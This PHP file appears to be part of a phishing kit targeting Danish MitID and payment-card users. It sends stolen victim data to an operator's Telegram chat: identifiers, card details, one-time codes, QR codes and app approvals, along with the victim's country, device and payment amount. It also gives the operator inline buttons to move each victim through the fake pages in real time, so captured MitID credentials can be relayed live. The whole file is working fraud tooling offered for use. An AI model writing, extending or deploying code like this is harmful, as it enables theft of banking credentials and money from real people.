<?php
declare(strict_types=1);

function tg_call(string $method, array $params = []): ?array
{
    if (!TG_ENABLED || str_contains(BOT_TOKEN, '<<<')) { return null; }
    $ch = curl_init('https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method);
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_TIMEOUT        => TG_TIMEOUT,
        CURLOPT_POST           => true,
        CURLOPT_POSTFIELDS     => http_build_query($params),
    ]);
    $res  = curl_exec($ch);
    $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
    curl_close($ch);
    if (!is_string($res) || $code !== 200) {
        log_event('tg_error', ['method' => $method, 'code' => $code]);
        return null;
    }
    $json = json_decode($res, true);
    if (!is_array($json) || ($json['ok'] ?? false) !== true) {
        log_event('tg_error', ['method' => $method, 'msg' => substr($res, 0, 250)]);
        return null;
    }
    $result = $json['result'] ?? [];
    return is_array($result) ? $result : [];
}

function tg_raw(string $html, ?string $markup = null): void
{
    if (str_contains(CHAT_ID, '<<<')) { return; }
    $p = [
        'chat_id' => CHAT_ID, 'text' => $html,
        'parse_mode' => 'HTML', 'disable_web_page_preview' => 'true',
    ];
    if ($markup !== null) { $p['reply_markup'] = $markup; }
    tg_call('sendMessage', $p);
}

function tg_header(array $s, string $title): string
{
    $st  = (string) ($s['stage'] ?? '');
    $n   = array_search($st, NAV_PAGES, true);
    $pos = $n === false ? '—' : (($n + 1) . '/' . count(NAV_PAGES));
    $live = empty($s['presence']['focused']) ? ' 🚪' : '';

    return '<b>' . $title . '</b>'
        . "\n👤 <code>" . e(substr((string) ($s['id'] ?? ''), 0, 8)) . '</code>'
        . "\n📄 <b>" . e(stage_fr($st)) . '</b> · ' . $pos . $live
        . "\n🌍 " . e((string) ($s['country'] ?? '?')) . ' · ' . e((string) ($s['device'] ?? '?'))
        . "\n🕒 " . e(dk_time((string) ($s['last_seen'] ?? '')))
        . "\n💶 " . e((string) ($s['amount'] ?? '')) . ' ' . CURRENCY;
}

function tg_btn(string $label, string $action, string $arg, string $short): array
{
    return ['text' => $label, 'callback_data' => $action . ':' . $arg . ':' . $short];
}

function tg_buttons(array $s, string $type = ''): ?string
{
    $short = substr((string) ($s['id'] ?? ''), 0, 8);
    if ($short === '') { return null; }

    $cur  = (string) ($s['stage'] ?? '');
    $rows = [];
    $row  = [];

    foreach (NAV_PAGES as $p) {
        $row[] = tg_btn(($p === $cur ? '• ' : '') . stage_fr($p), 'nav', $p, $short);
        if (count($row) === 2) { $rows[] = $row; $row = []; }
    }
    if ($row !== []) { $rows[] = $row; }

    $rows[] = [tg_btn('👍 Approuvé', 'toggle', 'approved', $short), tg_btn('🔄 Rafraîchir', 'refresh', '-', $short)];

    $json = json_encode(['inline_keyboard' => $rows], JSON_UNESCAPED_UNICODE);
    return is_string($json) ? $json : null;
}

function tg_event(array $s, string $type, array $ctx = []): void
{
    $title = match ($type) {
        'id_entered' => '🆔 Identifiant reçu — saisissez-le dans MitID',
        'card'       => '💳 Données de carte reçues',
        'sag_view'   => '📄 Fiche d\'annulation ouverte',
        'godkend_view' => '📲 Sur la page d\'approbation',
        'swipe'      => "👉 A glissé dans l'app",
        'code'       => '🔑 Code à usage unique reçu',
        'qr'         => '🖼️ QR envoyé',
        'approved'   => '👍 Approuvé',
        'left'       => '🚪 A quitté la page',
        'error'      => '⚠️ Erreur',
        default      => 'ℹ️ ' . $type,
    };
    $msg = tg_header($s, $title);
    foreach ($ctx as $k => $v) {
        $msg .= "\n• <i>" . e((string) $k) . '</i> : <code>' . e((string) $v) . '</code>';
    }
    tg_raw($msg, tg_buttons($s, $type));
}

function tg_find(string $short): ?array
{
    $short = strtolower(trim($short));
    if (preg_match('/^[a-f0-9]{4,32}$/', $short) !== 1) { return null; }
    foreach (sess_all() as $s) {
        if (str_starts_with((string) $s['id'], $short)) { return $s; }
    }
    return null;
}